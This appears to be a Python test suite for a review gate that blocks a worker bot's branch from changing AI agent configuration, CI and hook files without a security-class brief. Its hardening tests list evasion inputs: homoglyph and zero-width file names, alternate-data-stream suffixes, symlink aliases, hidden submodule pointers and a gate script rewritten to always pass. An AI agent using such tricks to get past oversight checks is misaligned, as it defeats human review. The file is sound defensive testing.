"""Tests for teamlib.gate_paths: the gate refuses a change to a host-executed configuration path (REL022 T-B) unless
the brief's Class is security and its Paths names that file exactly. Each test builds its own repository, commits a
work branch and runs team gate on it: the deny roots and how they match, the file [flow] gate executes, [gate]
config_paths, the one permission, the red verdict before anything runs, the fields of gate.json, --warm-cache, names
read NUL-separated, the plug-in into teamlib.gate, and that a receipt ignores the new fields. Hardened in T-E: names
as a file system folds them, every word of the gate command, submodule pointers, symbolic links that alias a config
path, the team folder, the limit of what Paths can name, and the texts that tell the lead (config.ini, brief.md)."""

from __future__ import annotations

import configparser
import contextlib
import importlib
import io
import hashlib
import json
import os
import subprocess
import sys
import unicodedata
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import test_receipt_build  # noqa: E402
from support import isolate_wouf_env  # noqa: E402
from test_team_cli import Project, team_module  # noqa: E402

SUITE = "echo suite-ran"
WHY = "host-executed configuration: "
ROOTS = (".claude/", ".codex/", ".cursor/", ".gemini/", ".vscode/", ".idea/", ".devcontainer/", ".mcp.json",
         ".agents/", ".github/workflows/", ".github/actions/", ".github/copilot-instructions.md", ".gitlab-ci.yml",
         ".circleci/", ".gitattributes", ".gitmodules", ".githooks/", ".husky/", ".pre-commit-config.yaml",
         "lefthook.yml", ".envrc", "AGENTS.md", "CLAUDE.md", "GEMINI.md", ".cursorrules", ".windsurfrules",
         ".opencode/", "opencode.json", "opencode.jsonc", ".windsurf/", ".devin/", ".continue/", ".continuerc.json",
         ".aider.conf.yml", ".aider.model.settings.yml", ".roo/", ".roomodes", ".roorules", ".cline/", ".clinerules",
         ".kiro/", ".zed/", ".rules", ".amazonq/", "AmazonQ.md", ".junie/", ".goose/", ".goosehints", ".qwen/",
         "QWEN.md", ".lsp.json", ".github/hooks/", ".github/copilot/", ".github/agents/", ".github/mcp.json",
         ".github/skills/", ".github/instructions/", ".github/prompts/", "AGENT.md", "AGENTS.local.md")
# T-41: Amp, ratchet, Grok Build, Antigravity's older .agent/, Factory Droid, Kilo Code, Warp (checked 2026-12-18).
NEW_ROOTS = (".amp/", ".ratchet/", ".grok/", ".agent/", ".factory/", ".kilocode/", ".kilo/", "kilo.jsonc", "WARP.md")
ROOTS += NEW_ROOTS
CONFIG_INI = Path(__file__).resolve().parents[1] / ".agents" / "team" / "config.ini"
BRIEF_SKILL = Path(__file__).resolve().parents[1] / ".agents" / "skills" / "brief.md"
EMPTY_TREE = "4b825dc642cb6eb9a060e54bf8d69288fbee4904"


def setUpModule() -> None:
    isolate_wouf_env()


def gate_paths():
    team_module().registry()
    return importlib.import_module("teamlib.gate_paths")


class RootsTest(unittest.TestCase):
    def test_one_core_constant_holds_the_deny_roots(self) -> None:
        team_module()
        core = importlib.import_module("teamlib.core")
        self.assertEqual(tuple(core.CONFIG_ROOTS), ROOTS)

    def test_a_root_matches_its_bare_name_and_all_below_it_at_any_depth_ignoring_case(self) -> None:
        leaf = gate_paths()
        for path in (".claude", ".claude/settings.json", ".claude/hooks/deep/run.sh", "pkg/.claude/settings.json",
                     ".CLAUDE/Settings.json", "AGENTS.md", "agents.md", "docs/sub/Agents.MD", "AGENTS.md/below",
                     ".mcp.json", "a/b/.MCP.JSON", ".agents/bin/team", ".agents", ".github/workflows/ci.yml",
                     ".github/workflows", "sub/.GitHub/Workflows/ci.yml", ".github/actions/x/action.yml",
                     ".github/copilot-instructions.md", ".gitlab-ci.yml", ".circleci/config.yml", ".gitattributes",
                     "vendor/.gitattributes", ".gitmodules", ".githooks/pre-commit", ".husky/pre-push",
                     ".pre-commit-config.yaml", "lefthook.yml", ".envrc", "CLAUDE.md", "GEMINI.md", ".cursorrules",
                     ".windsurfrules", ".codex/config.toml", ".cursor/rules/a.mdc", ".gemini/settings.json",
                     ".vscode/tasks.json", ".idea/workspace.xml", ".devcontainer/devcontainer.json",
                     ".opencode/plugins/x.ts", "opencode.json", "sub/OpenCode.JSONC", ".windsurf/workflows/w.md",
                     ".devin/hooks.v1.json", ".continue/config.yaml", ".continuerc.json", ".aider.conf.yml",
                     ".aider.model.settings.yml", ".roo/mcp.json", ".roomodes", ".roorules", ".cline/hooks/h.sh",
                     ".clinerules", ".clinerules/a.md", ".kiro/hooks/a.json", ".zed/tasks.json", ".rules", "pkg/.Rules",
                     ".amazonq/mcp.json", "AmazonQ.md", ".junie/mcp/mcp.json", ".goose/recipes/r.yaml", ".goosehints",
                     ".qwen/settings.json", "QWEN.md", ".lsp.json", ".github/hooks/h.json",
                     ".github/copilot/settings.json", ".github/agents/a.agent.md", ".github/mcp.json",
                     ".github/skills/s/SKILL.md", ".github/instructions/a.instructions.md",
                     ".github/prompts/p.prompt.md", "AGENT.md", "docs/agent.md", "AGENTS.local.md",
                     ".amp", ".amp/settings.json", ".amp/plugins/ratchet.ts", "sub/.AMP/Settings.json", ".ratchet",
                     ".ratchet/checks.yaml", "sub/.RATCHET/checks.yaml", ".ratchet/models.yaml", ".grok/hooks/pre.json",
                     ".grok/plugins/p/x.js", "a/b/.Grok/skills/s/SKILL.md", ".agent", ".agent/rules/a.md",
                     ".agent/workflows/b.md", "pkg/.AGENT/rules/c.md", ".factory/mcp.json",
                     ".factory/settings.local.json", "x/.Factory/droids/d.md", ".kilo/rules/x.md", "kilo.jsonc",
                     "sub/KILO.JSONC", ".kilocode/rules/y.md", "a/.KiloCode/rules/z.md", "WARP.md", "docs/WARP.md",
                     "pkg/warp.md"):
            with self.subTest(path=path):
                self.assertTrue(leaf.under_root(path, ROOTS), path)
        for path in ("README.md", ".claudex/settings.json", "x.claude/settings.json", "docs/AGENTS.md.txt",
                     "MY-AGENTS.md", "my.mcp.json", ".github/CODEOWNERS", ".github/workflow/ci.yml",
                     "workflows/ci.yml", "github/workflows/ci.yml", "agents/bin/team", "src/envrc", "lefthook.yml.bak",
                     ".github/dependabot.yml", "actions/x.yml", "opencode.json.bak", "my.rules", "rules", ".rules.md",
                     ".github/hook/x.json", ".github/agent/x.md", ".github/prompt/p.md", "github/prompts/p.md",
                     ".zedx/settings.json", ".kirox/hooks/a.json", ".rooignore", ".clineignore", "AGENT.mdx",
                     "MY-AGENT.md", "QWEN.md.bak", "lsp.json", ".agentx/a", "amp.md", "src/ratchet.py",
                     "grok/notes.md", "factory.py", "warp.md.bak", "amp/settings.json", ".ampx/settings.json",
                     "ratchet/checks.yaml", ".grokx/hooks/a.json", ".agents.bak/x", "agent/rules/a.md",
                     "factory/mcp.json", ".kilox/rules/x.md", "kilo/rules/x.md", "kilo.json", "kilocode/rules/y.md",
                     "MY-WARP.md", "WARP.mdx"):
            with self.subTest(path=path):
                self.assertFalse(leaf.under_root(path, ROOTS), path)

    def test_a_name_is_compared_as_a_file_system_folds_it(self) -> None:
        leaf = gate_paths()
        nfd = unicodedata.normalize("NFD", "\u00e9tudes.json")
        self.assertNotEqual(nfd, "\u00e9tudes.json")
        for path in (".Claude/settings.json", ".claude./settings.json", ".claude::$DATA", ".claude::$DATA/x",
                     ".cl\u200baude/settings.json", "\ufeff.claude/x", ".claude\u200d", ".claude /x", ".claude. ./x",
                     ".claude .::$INDEX_ALLOCATION/x", "\uff0eclaude/x", ".\uff23\uff2c\uff21\uff35\uff24\uff25/x",
                     ".\u217dlaude/x", "AGENTS.md.", "agents.MD::$DATA", "AGENTS.md:stream", "A\u00adGENTS.md",
                     "sub/.GITHUB./Workflows /ci.yml", ".github\\workflows\\ci.yml", ".claude\\settings.json",
                     "\u00c9tudes.json", nfd, "dir/" + nfd.upper(), "stra\u00dfe/x", "STRASSE/x",
                     "GEM\u0131N\u0131.md", ".github/act\u0131ons/x/action.yml", ".g\u0131thub/workflows/ci.yml",
                     "\u212aEEP/.vscode/x", "AGENT\u017f.md"):
            with self.subTest(path=path):
                self.assertTrue(leaf.under_root(path, (*ROOTS, "\u00e9tudes.json", "stra\u00dfe/")), ascii(path))
        for path in ("claude/settings.json", ".claudes/x", ".clau.de/x", "x:.claude/y", "AGENTS.mdx", "AGENTS:md"):
            with self.subTest(path=path):
                self.assertFalse(leaf.under_root(path, ROOTS), path)

    def test_a_component_that_begins_with_a_dot_and_is_not_ascii_is_denied(self) -> None:
        leaf = gate_paths()
        rules = leaf.rules_of(configparser.ConfigParser(), "")
        for path in (".\u0441laude/settings.json", "pkg/.cl\u0430ude/x", ".claud\u00e9", "\u200b.\u0441laude/x",
                     ".caf\udce9/x", ".\u00e9"):
            with self.subTest(path=path):
                self.assertTrue(leaf.is_config(leaf.fold_parts(path), rules), ascii(path))
        for path in ("\u0441laude/settings.json", "caf\u00e9/.keep", "docs/\u00fcber.md", ".dotfile", "a.\u00e9"):
            with self.subTest(path=path):
                self.assertFalse(leaf.is_config(leaf.fold_parts(path), rules), ascii(path))

    def test_every_word_of_the_gate_command_is_a_candidate_file(self) -> None:
        leaf = gate_paths()
        for command, file in (("bash -o pipefail scripts/check.sh", "scripts/check.sh"),
                              ("python3 -W error x.py", "x.py"), ("python3 -m mod", "mod.py"),
                              ("python3 -m mod", "mod/__main__.py"), ("python3 -m pkg.sub.mod", "pkg/sub/mod.py"),
                              ("python3 -mpkg.mod", "pkg/mod/__main__.py"), ("/bin/sh x.sh", "x.sh"),
                              ("env sh x.sh", "x.sh"), ("A=1 sh x.sh", "x.sh"), ("exec sh x.sh", "x.sh"),
                              ("sh -c 'sh x.sh'", "x.sh"), ("cd d && sh x.sh", "d/x.sh"), ("python x.py", "x.py"),
                              ("scripts/pre-gate.sh", "scripts/pre-gate.sh"), ("./check --fast", "check"),
                              ("sh -e ./scripts/pre-gate.sh", "scripts/pre-gate.sh"), ("make test", "make"),
                              ("sh a.sh&&sh b.sh", "b.sh"), ("sh a.sh;sh b.sh||sh c.sh", "c.sh"),
                              ("cat x.sh|sh", "x.sh"), ("sh -c \"sh -c 'cd d; ./x.sh'\"", "d/x.sh"),
                              ("GATE=./x.sh sh -c '$GATE'", "x.sh"), ("sh <x.sh", "x.sh"), ("sh $(cat x.sh)", "x.sh"),
                              ("cd a && cd b && sh x.sh", "a/b/x.sh"), ("cd d && python3 -m mod", "d/mod.py"),
                              ("sh Scripts/CHECK.sh", "scripts/check.sh"), ("sh 'unclosed x.sh", "x.sh"),
                              # from the reviews of T-E: a subshell, a path with a space, attached operators
                              ("(cd d && sh x.sh)", "d/x.sh"),
                              ("sh -c '(cd scripts && sh check.sh)'", "scripts/check.sh"),
                              ("sh 'my scripts/check.sh'", "my scripts/check.sh"),
                              ("sh -c \"sh 'my scripts/check.sh'\"", "my scripts/check.sh"),
                              ("sh scripts/check.sh>gate.out", "scripts/check.sh"), ("sh<x.sh", "x.sh"),
                              ("sh x.sh&", "x.sh"), ("sh x.sh 2>&1", "x.sh"),
                              ("node --require=./hook.js t.js", "hook.js"),
                              ("sh $PWD/x.sh", "x.sh"), ("sh \"${ROOT}\"/bin/x.sh", "bin/x.sh"),
                              ("cd -- d && sh x.sh", "d/x.sh"), ("pushd d; sh x.sh", "d/x.sh"),
                              ("env -C d sh x.sh", "d/x.sh"), ("make -C build check", "build/check"),
                              ("{ cd d; sh x.sh; }", "d/x.sh"), ("(cd a) && (cd b && sh x.sh)", "b/x.sh"),
                              ("sh $(pwd)/x.sh", "x.sh"), ("sh `pwd`/bin/x.sh", "bin/x.sh"),
                              ("(cd a && sh x.sh); cd b && cd c && sh y.sh", "b/c/y.sh"),
                              ("cd $PWD/d && sh x.sh", "d/x.sh"),
                              ("python3 -m unittest tests.test_a", "tests/test_a.py")):
            with self.subTest(command=command, file=file):
                self.assertIn(file, leaf.command_files(command))
        self.assertEqual(leaf.command_files(""), set())
        self.assertFalse(hasattr(leaf, "command_file"), "one guessed script is no longer the rule")

    def test_config_ini_lists_the_new_roots_in_the_order_of_core(self) -> None:
        comments = " ".join(line.lstrip("# ") for line in CONFIG_INI.read_text(encoding="utf-8").splitlines()
                            if line.startswith("#"))
        start = comments.index("AGENTS.local.md")
        found = [comments.find(root, start) for root in NEW_ROOTS]
        self.assertNotIn(-1, found, comments[start:start + 400])
        self.assertEqual(found, sorted(found), "config.ini names the new roots in the order of core.CONFIG_ROOTS")

    def test_config_ini_documents_config_paths_commented_out(self) -> None:
        text = CONFIG_INI.read_text(encoding="utf-8")
        self.assertIn("# config_paths =", text)
        ini = configparser.ConfigParser(interpolation=None)
        ini.read_string(text)
        self.assertFalse(ini.has_option("gate", "config_paths"))
        comments = "\n".join(line for line in text.splitlines() if line.startswith("#"))
        for phrase in ("[gate] config_paths", "Class: security", "only adds"):
            self.assertIn(phrase, comments)
        flat = " ".join(line.lstrip("# ") for line in comments.splitlines()).lower()
        for phrase in ("every word of the [flow] gate command", "scripts the gate script calls are not found",
                       "[gate] main = <branch>: the branch", "the team folder",
                       "name in [flow] gate only files that must not change without class security"):
            self.assertIn(phrase, flat)

    def test_the_brief_skill_says_it_in_one_short_sentence_and_keeps_six_sections(self) -> None:
        text = BRIEF_SKILL.read_text(encoding="utf-8")
        found = [sentence for sentence in text.replace("\n", " ").split(". ") if "host-executed config" in sentence]
        self.assertEqual(len(found), 1, found)
        sentence = found[0].strip() + "."
        self.assertLessEqual(len(sentence.encode()), 150, sentence)
        for phrase in ("Class: security", "exact file", "Paths"):
            self.assertIn(phrase, sentence)
        self.assertEqual([line for line in text.splitlines() if line.startswith("## ")],
                         ["## When to use", "## Required inputs and access", "## Sequence of work",
                          "## How to validate the result", "## What to return", "## What requires approval"])

    def test_the_team_folder_is_a_deny_root_when_it_lies_in_the_project(self) -> None:
        leaf = gate_paths()
        project = Path("/srv/project")
        ini = configparser.ConfigParser()
        for folder, root in ((project / "ops" / "Team", [("ops", "team")]), (project / "team", [("team",)]),
                             (project, []), (Path("/srv/elsewhere/team"), []), (Path("/srv/project-2/team"), [])):
            with self.subTest(folder=folder), mock.patch.object(leaf, "PROJECT", project), \
                    mock.patch.object(leaf, "team_dir", return_value=folder):
                self.assertEqual(leaf.team_root(), root)
                rules = leaf.rules_of(ini, "")
                for path in ("ops/team/config.ini", "OPS/Team./bots/worker.md", "ops/team"):
                    self.assertEqual(leaf.is_config(leaf.fold_parts(path), rules), bool(root), path)
                self.assertFalse(leaf.is_config(leaf.fold_parts("ops/teams/x"), rules))


class Gate(unittest.TestCase):
    def setUp(self) -> None:
        self.p = Project(mode="host")
        self.addCleanup(self.p.close)
        self.plain = self.p.config.read_text()
        self.configure(SUITE)
        self.repo = Path(self.p.tmp.name) / "target"
        self.repo.mkdir()
        self.env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
        self.git("init", "-q")
        self.git("symbolic-ref", "HEAD", "refs/heads/main")
        for key, value in (("user.name", "Test"), ("user.email", "test@example.invalid"), ("commit.gpgsign", "false")):
            self.git("config", key, value)
        self.main = self.commit({"README.md": "start\n", "AGENTS.md": "rules\n", "scripts/check.sh": "echo checked\n",
                                 ".claude/settings.json": "{}\n"})
        self.brief = Path(self.p.tmp.name) / "brief.md"

    def configure(self, command: str, extra: str = "") -> None:
        self.p.config.write_text(f"{self.plain}\n[flow]\ngate = {command}\n{extra}")

    def git(self, *args: str) -> str:
        return subprocess.run(["git", "-C", str(self.repo), *args], check=True, capture_output=True, text=True,
                              env=self.env).stdout.strip()

    def commit(self, files: dict) -> str:
        for name, text in files.items():
            path = self.repo / name
            if text is None:
                self.git("rm", "-q", name)
                continue
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
            self.git("add", name)
        self.git("commit", "-q", "-m", "change")
        return self.git("rev-parse", "HEAD")

    def work(self, files: dict) -> str:
        self.git("checkout", "-q", "-B", "work", self.main)
        return self.commit(files)

    def gate(self, brief: str | None = None, *more: str, ref: str = "work") -> tuple:
        args = ["gate", "T-1", "--repo", f"{self.repo}@{ref}", "--base", self.main, *more]
        if brief is not None:
            self.brief.write_text(f"Task: T-1\nObjective: a change\n{brief}", encoding="utf-8")
            args += ["--brief", str(self.brief)]
        done = self.p.team(*args)
        path = self.folder() / "gate.json"
        self.assertTrue(path.is_file(), f"team gate wrote no gate.json:\n{done.stdout[-2000:]}{done.stderr[-2000:]}")
        return done, json.loads(path.read_text())

    def folder(self) -> Path:
        return self.p.root / ".agents" / "team" / "env" / "gate" / "T-1"

    def assert_denied(self, done, state: dict, denied: list, config: list | None = None) -> None:
        """Red before anything runs: exit 1, no bundle, no log, the why and both fields."""
        self.assertEqual(done.returncode, 1, done.stdout + done.stderr)
        self.assertEqual(state["state"], "red")
        self.assertEqual(state["why"], WHY + ", ".join(denied[:10]))
        self.assertIn(f"gate T-1 red: {WHY}", done.stdout)
        self.assertIsNone(state["code"])
        self.assertEqual(state["config_denied"], denied)
        self.assertEqual(state["config_paths"], denied if config is None else config)
        self.assertFalse((self.folder() / "repo.bundle").exists(), "a denied gate bundles nothing")
        self.assertFalse((self.folder() / "gate.log").exists(), "a denied gate runs nothing")

    def assert_green(self, done, state: dict, config: list) -> None:
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertEqual((state["state"], state["why"]), ("green", "gate command passed"))
        self.assertEqual((state["config_paths"], state["config_denied"]), (config, []))
        self.assertIn("suite-ran", (self.folder() / "gate.log").read_text())


class DenyTest(Gate):
    def test_a_change_without_a_config_path_is_green_with_both_fields_empty(self) -> None:
        self.work({"README.md": "changed\n", "docs/agents/notes.md": "not a root\n"})
        self.assert_green(*self.gate(), [])
        self.assert_green(*self.gate("Paths: README.md docs/**\n"), [])

    def test_a_config_path_is_red_without_a_brief_and_without_paths(self) -> None:
        self.work({"AGENTS.md": "run this on the lead's computer\n", "README.md": "changed\n"})
        self.assert_denied(*self.gate(), ["AGENTS.md"])
        self.assert_denied(*self.gate(""), ["AGENTS.md"])
        self.assert_denied(*self.gate("Class: security\n"), ["AGENTS.md"])

    def test_every_root_is_denied_when_changed_added_or_deleted(self) -> None:
        files = {root + "x" if root.endswith("/") else root: "new\n" for root in ROOTS}
        files.update({"AGENTS.md": "changed\n", ".claude/settings.json": None, "pkg/Deep/.MCP.json": "{}\n"})
        self.work(files)
        done, state = self.gate("Class: security\nPaths: **\n")
        expected = sorted(files)
        self.assertEqual(len(expected), len(ROOTS) + 2)
        self.assert_denied(done, state, expected)
        self.assertEqual(state["why"].count(", "), 9, "the why names at most 10 paths")

    def test_only_class_security_with_the_exact_file_in_paths_is_allowed(self) -> None:
        self.work({"AGENTS.md": "changed\n", ".agents/team/config.ini": "[team]\n", "README.md": "changed\n"})
        both = [".agents/team/config.ini", "AGENTS.md"]
        self.assert_green(*self.gate("Class: security\nPaths: README.md AGENTS.md .agents/team/config.ini\n"), both)
        self.assert_green(*self.gate("Class: security\nPaths: README.md, AGENTS.md, .agents/team/config.ini\n"), both)
        for label, lines, denied in (
                ("Class standard", "Class: standard\nPaths: README.md AGENTS.md .agents/team/config.ini\n", both),
                ("no Class", "Paths: README.md AGENTS.md .agents/team/config.ini\n", both),
                ("Class complex", "Class: complex\nPaths: README.md AGENTS.md .agents/team/config.ini\n", both),
                ("a ** wildcard", "Class: security\nPaths: README.md AGENTS.md .agents/**\n",
                 [".agents/team/config.ini"]),
                ("a folder", "Class: security\nPaths: README.md AGENTS.md .agents/ .agents/team/\n",
                 [".agents/team/config.ini"]),
                ("a * wildcard", "Class: security\nPaths: README.md AGENTS.md .agents/team/*.ini\n",
                 [".agents/team/config.ini"]),
                ("a ? wildcard", "Class: security\nPaths: README.md AGENTS.m? .agents/team/config.ini\n",
                 ["AGENTS.md"]),
                ("another case", "Class: security\nPaths: ** agents.md .agents/team/config.ini\n", ["AGENTS.md"]),
                ("everything", "Class: security\nPaths: **\n", both)):
            with self.subTest(case=label):
                self.assert_denied(*self.gate(lines), denied, both)

    def test_a_file_named_as_a_wildcard_is_not_allowed_by_its_own_name(self) -> None:
        self.work({".agents/**": "a file whose name is two stars\n"})
        self.assert_denied(*self.gate("Class: security\nPaths: .agents/**\n"), [".agents/**"])

    def test_outside_paths_comes_first_and_gate_json_still_has_both_fields(self) -> None:
        self.work({"AGENTS.md": "changed\n", "README.md": "changed\n"})
        done, state = self.gate("Class: security\nPaths: README.md\n")
        self.assertEqual(done.returncode, 1)
        self.assertEqual(state["why"], "outside Paths: AGENTS.md")
        self.assertEqual((state["config_paths"], state["config_denied"]), (["AGENTS.md"], ["AGENTS.md"]))

    def test_denied_without_a_gate_command_too(self) -> None:
        self.p.config.write_text(self.plain)
        self.work({"CLAUDE.md": "@AGENTS.md\n"})
        self.assert_denied(*self.gate(), ["CLAUDE.md"])
        done, state = self.gate("Class: security\nPaths: CLAUDE.md\n")
        self.assertEqual((done.returncode, state["state"]), (0, "green"))
        self.assertEqual((state["config_paths"], state["config_denied"]), (["CLAUDE.md"], []))

    def test_names_are_read_nul_separated(self) -> None:
        # a name with a line break is one name: no part of it is a config path, and a config path keeps its bytes
        self.work({"notes\nAGENTS.md": "one file, no root\n", "README.md": "changed\n"})
        self.assert_green(*self.gate(), [])
        self.work({".claude/a\tb\nc.json": "{}\n", "dir/\"quoted\"/CLAUDE.md": "x\n"})
        done, state = self.gate()
        self.assertEqual(done.returncode, 1, done.stdout + done.stderr)
        self.assertEqual(state["config_denied"], [".claude/a\tb\nc.json", "dir/\"quoted\"/CLAUDE.md"])
        self.assertEqual(state["why"], WHY + ".claude/a\\tb\\nc.json, dir/\"quoted\"/CLAUDE.md")
        self.assertNotIn("a\tb\nc.json", done.stdout)

    def test_a_name_that_is_no_utf8_is_denied_and_recorded(self) -> None:
        self.git("checkout", "-q", "-B", "work", self.main)
        folder = os.fsencode(self.repo / ".claude")
        with open(os.path.join(folder, b"caf\xe9.json"), "wb") as handle:
            handle.write(b"{}\n")
        subprocess.run(["git", "-C", str(self.repo), "add", "-A"], check=True, env=self.env)
        self.git("commit", "-q", "-m", "change")
        done, state = self.gate()
        self.assertEqual(done.returncode, 1, done.stdout + done.stderr)
        self.assertEqual(state["config_denied"], [".claude/caf\udce9.json"])
        self.assertTrue(state["why"].startswith(WHY + ".claude/caf\\udce9.json"))


class CommandFileTest(Gate):
    def test_the_file_the_gate_command_executes_is_denied_when_changed(self) -> None:
        for command in ("scripts/check.sh", "./scripts/check.sh --all", "sh scripts/check.sh", "bash scripts/check.sh",
                        "python3 scripts/check.sh", "sh -e ./scripts/check.sh"):
            with self.subTest(command=command):
                self.configure(command)
                self.work({"scripts/check.sh": "echo always green\n"})
                self.assert_denied(*self.gate(), ["scripts/check.sh"])
                self.assert_denied(*self.gate("Class: security\nPaths: scripts/**\n"), ["scripts/check.sh"])
                self.assert_denied(*self.gate("Class: standard\nPaths: scripts/check.sh\n"), ["scripts/check.sh"])
        self.configure("sh scripts/check.sh")
        done, state = self.gate("Class: security\nPaths: scripts/check.sh\n")
        self.assertEqual((done.returncode, state["state"], state["code"]), (0, "green", 0))
        self.assertEqual((state["config_paths"], state["config_denied"]), (["scripts/check.sh"], []))

    def test_only_when_changed_and_only_that_file(self) -> None:
        self.configure("sh scripts/check.sh")
        self.work({"README.md": "changed\n", "scripts/other.sh": "echo other\n"})
        done, state = self.gate()
        self.assertEqual((done.returncode, state["state"]), (0, "green"), done.stdout)
        self.assertEqual((state["config_paths"], state["config_denied"]), ([], []))
        # another command: the file is no gate file any more
        self.configure(SUITE)
        self.work({"scripts/check.sh": "echo changed\n"})
        self.assert_green(*self.gate(), [])


class ConfigKeyTest(Gate):
    def test_gate_config_paths_adds_globs(self) -> None:
        self.configure(SUITE, "[gate]\nconfig_paths = Makefile, ci/**  tools/*.SH\n")
        self.work({"Makefile": "test:\n", "ci/deep/run.yml": "x\n", "tools/build.sh": "x\n",
                   "tools/sub/build.sh": "x\n", "README.md": "changed\n"})
        denied = ["Makefile", "ci/deep/run.yml", "tools/build.sh"]
        self.assert_denied(*self.gate(), denied)
        self.assert_denied(*self.gate("Class: security\nPaths: Makefile ci/** tools/build.sh README.md tools/sub/**\n"),
                           ["ci/deep/run.yml"], denied)
        self.assert_green(*self.gate("Class: security\nPaths: Makefile ci/deep/run.yml tools/build.sh README.md "
                                     "tools/sub/build.sh\n"), denied)

    def test_gate_config_paths_only_adds_no_value_takes_a_root_away(self) -> None:
        for value in ("", "none", "!AGENTS.md", "-AGENTS.md", "README.md"):
            with self.subTest(value=value):
                self.configure(SUITE, f"[gate]\nconfig_paths = {value}\n")
                self.work({"AGENTS.md": "changed\n"})
                self.assert_denied(*self.gate(), ["AGENTS.md"])


class HardeningTest(Gate):
    """T-E: what a worker bot can do with the names, modes and links of its branch."""

    def link(self, name: str, target: str) -> None:
        path = self.repo / name
        path.parent.mkdir(parents=True, exist_ok=True)
        os.symlink(target, path)
        self.git("add", name)

    def base(self, files: dict, links: dict) -> None:
        """A new main: files and links that are there before the worker's branch starts."""
        self.git("checkout", "-q", "-B", "main", self.main)
        for name, target in links.items():
            self.link(name, target)
        self.main = self.commit(files)

    def pointer(self, name: str, commit: str | None) -> None:
        if commit is None:
            self.git("update-index", "--force-remove", name)
        else:
            self.git("update-index", "--add", "--cacheinfo", f"160000,{commit},{name}")

    def other_commit(self, text: str) -> str:
        return self.git("commit-tree", EMPTY_TREE, "-m", text)

    def test_folded_names_are_denied_by_the_gate(self) -> None:
        names = [".Claude/settings.json", ".claude./hook.sh", ".claude::$DATA", ".cl\u200baude/x.json",
                 "agents.MD.", ".\u0441laude/settings.json", unicodedata.normalize("NFD", "\u00e9tudes/run.sh")]
        self.configure(SUITE, "[gate]\nconfig_paths = \u00c9tudes/**\n")
        self.git("rm", "-q", "-r", ".claude")  # a case-folding file system would merge the two folders
        self.main = self.commit({"README.md": "base\n"})
        self.work({name: "x\n" for name in names} | {"README.md": "changed\n"})
        for brief in (None, "Class: security\nPaths: **\n"):
            done, state = self.gate(brief)
            self.assertEqual((done.returncode, state["state"]), (1, "red"), done.stdout)
            self.assertEqual((state["config_paths"], state["config_denied"]), (sorted(names), sorted(names)))
            self.assertNotIn("\u200b", done.stdout, "an invisible character is shown escaped")
        # a name that is not ASCII cannot be named in Paths (the gate reads its own list quoted): it stays red
        done, state = self.gate("Class: security\nPaths: README.md " + " ".join(names) + "\n")
        self.assertEqual((done.returncode, state["state"], state["config_denied"]), (1, "red", []), done.stdout)
        plain = sorted(name for name in names if name.isascii())
        self.work({name: "x\n" for name in plain} | {"README.md": "changed\n"})
        self.assert_green(*self.gate("Class: security\nPaths: README.md " + " ".join(plain) + "\n"), plain)

    def test_the_gate_command_forms_of_the_brief_deny_their_file(self) -> None:
        for command, file in (("bash -o pipefail scripts/check.sh", "scripts/check.sh"),
                              ("python3 -W error x.py", "x.py"), ("python3 -m mod", "mod.py"),
                              ("python3 -m mod", "mod/__main__.py"), ("/bin/sh x.sh", "x.sh"),
                              ("env sh x.sh", "x.sh"), ("A=1 sh x.sh", "x.sh"), ("exec sh x.sh", "x.sh"),
                              ("sh -c 'sh x.sh'", "x.sh"), ("cd d && sh x.sh", "d/x.sh"), ("python x.py", "x.py"),
                              ("sh X.SH", "x.sh"), ("(cd d && sh x.sh)", "d/x.sh"),
                              ("sh 'my scripts/check.sh'", "my scripts/check.sh"), ("sh x.sh>gate.out", "x.sh")):
            with self.subTest(command=command, file=file):
                self.configure(command)
                self.work({file: "exit 0\n", "README.md": "changed\n"})
                self.assert_denied(*self.gate(), [file])
                self.assert_denied(*self.gate("Class: security\nPaths: **\n"), [file])

    def test_a_submodule_pointer_is_a_config_path_under_any_name(self) -> None:
        one, two = self.other_commit("one"), self.other_commit("two")
        self.git("checkout", "-q", "-B", "work", self.main)
        self.pointer("vendor/lib", one)
        self.commit({"README.md": "changed\n"})
        self.assert_denied(*self.gate(), ["vendor/lib"])
        self.assert_denied(*self.gate("Class: security\nPaths: vendor/** README.md\n"), ["vendor/lib"])
        done, state = self.gate("Class: security\nPaths: vendor/lib README.md\n")
        self.assertEqual((done.returncode, state["config_paths"], state["config_denied"]), (0, ["vendor/lib"], []))
        self.main = self.git("rev-parse", "work")  # the pointer is there: a bump and a removal are denied too
        for label, commit in (("bumped", two), ("deleted", None)):
            with self.subTest(pointer=label):
                self.git("checkout", "-q", "-B", "work", self.main)
                self.pointer("vendor/lib", commit)
                self.commit({})
                self.assert_denied(*self.gate(), ["vendor/lib"])

    def test_no_git_setting_hides_a_submodule_pointer(self) -> None:
        self.git("checkout", "-q", "-B", "work", self.main)
        self.pointer("docs/data", self.other_commit("one"))
        self.commit({})
        self.git("config", "diff.ignoreSubmodules", "all")
        self.assertEqual(self.git("diff", "--name-only", self.main, "work"), "", "git's own list hides the pointer")
        self.assert_denied(*self.gate(), ["docs/data"])

    def test_a_link_the_branch_adds_changes_or_deletes_is_a_config_path_under_any_name(self) -> None:
        self.base({"lib/x.py": "x\n", "v1/k": "x\n", "v2/k": "x\n", "plain.txt": "x\n"},
                  {"docs/latest": "../v1", "bin/tool": "../lib/x.py", "old": "v1"})
        self.git("checkout", "-q", "-B", "work", self.main)
        self.link("vendor/lib", "../lib")                      # added
        self.git("rm", "-q", "docs/latest", "old", "bin/tool", "plain.txt")
        self.link("docs/latest", "../v2")                      # retargeted
        self.link("plain.txt", "lib/x.py")                     # a file turned into a link
        self.commit({"bin/tool": "#!/bin/sh\n", "README.md": "changed\n"})   # a link turned into a file; old: deleted
        links = ["bin/tool", "docs/latest", "old", "plain.txt", "vendor/lib"]
        self.assert_denied(*self.gate(), links)
        self.assert_denied(*self.gate("Class: security\nPaths: **\n"), links)
        self.assert_denied(*self.gate("Class: standard\nPaths: README.md " + " ".join(links) + "\n"), links)
        self.assert_green(*self.gate("Class: security\nPaths: README.md " + " ".join(links) + "\n"), links)
        # links that are there and do not change cost nothing
        self.work({"lib/x.py": "changed\n", "v1/k": "changed\n", "README.md": "changed\n"})
        self.assert_green(*self.gate(), [])

    def test_a_name_that_is_twice_in_a_hand_written_tree_keeps_its_link_or_pointer(self) -> None:
